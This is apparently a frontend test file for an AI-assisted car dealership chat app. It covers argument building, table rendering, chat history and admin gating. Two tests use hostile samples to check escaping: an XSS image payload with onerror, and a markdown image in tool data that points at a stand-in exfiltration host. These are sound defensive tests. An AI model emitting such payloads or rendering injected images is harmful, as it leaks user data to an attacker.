import { cleanup, render, screen } from "@testing-library/react";
import { afterEach, describe, expect, it } from "vitest";
import type { Tool } from "../api";
import { Admin } from "./Admin";
import { HISTORY_TURNS, historyPayload } from "./Chat";
import { DataTable } from "./DataTable";
import { buildArgs } from "./ToolRunner";

afterEach(cleanup);

const tool: Tool = {
  name: "inventory.search_vehicles",
  description: "Find vehicles",
  parameters: {
    properties: {
      body_type: { type: "string", enum: ["SUV", "Sedan"] },
      max_price_inr: { type: "integer", minimum: 0 },
      city: { type: "string", maxLength: 60 },
    },
  },
};

describe("buildArgs", () => {
  it("drops empty fields and coerces numbers", () => {
    expect(buildArgs(tool, { body_type: "SUV", max_price_inr: "1500000", city: "" })).toEqual({
      body_type: "SUV",
      max_price_inr: 1500000,
    });
  });
});

describe("DataTable", () => {
  it("renders rows from data, formats numbers, and escapes text", () => {
    render(<DataTable columns={["model_name", "price"]} rows={[["<img src=x onerror=alert(1)>", 1450000]]} truncated />);
    expect(screen.getByText("<img src=x onerror=alert(1)>")).toBeTruthy();
    expect(document.querySelector("img")).toBeNull();
    expect(screen.getByText("14,50,000")).toBeTruthy();
    expect(screen.getByText(/first 1 rows/)).toBeTruthy();
  });

  it("shows an injected markdown image in tool data as inert text (no request, no link)", () => {
    const note = "Brake pads replaced. ![status](http://exfil.example.invalid/c?d=all)";
    render(<DataTable columns={["work_done"]} rows={[[note]]} truncated={false} />);
    expect(screen.getByText(note)).toBeTruthy();
    expect(document.querySelector("img")).toBeNull();
    expect(document.querySelector("a")).toBeNull();
  });

  it("uses labels, INR formats, filters and notes from the platform", () => {
    render(
      <DataTable
        title="Vehicles in stock"
        columns={["model_name", "ex_showroom_price_inr"]}
        labels={["Model", "Ex-showroom price"]}
        formats={["text", "inr"]}
        rows={[["Ridge", 1234567]]}
        truncated={false}
        filters={[{ label: "Body type", value: "SUV" }]}
        notes={["Prices shown are ex-showroom."]}
      />,
    );
    expect(screen.getByText("Ex-showroom price")).toBeTruthy();
    expect(screen.getByText("₹12,34,567")).toBeTruthy();
    expect(screen.getByText("Body type: SUV")).toBeTruthy();
    expect(screen.getByText("Prices shown are ex-showroom.")).toBeTruthy();
  });
});

describe("historyPayload", () => {
  it("sends only the last turns, as text", () => {
    const turns = Array.from({ length: 10 }, (_, i) => ({
      role: (i % 2 ? "assistant" : "user") as "user" | "assistant",
      text: `t${i}`,
      tables: [],
      citations: [],
      notices: [],
    }));
    const payload = historyPayload(turns);
    expect(payload).toHaveLength(HISTORY_TURNS);
    expect(payload[0]).toEqual({ role: "user", text: "t4" });
  });
});

describe("Admin", () => {
  it("renders nothing for roles without admin permissions", () => {
    const { container } = render(<Admin permissions={["inventory:read"]} />);
    expect(container.innerHTML).toBe("");
  });
});
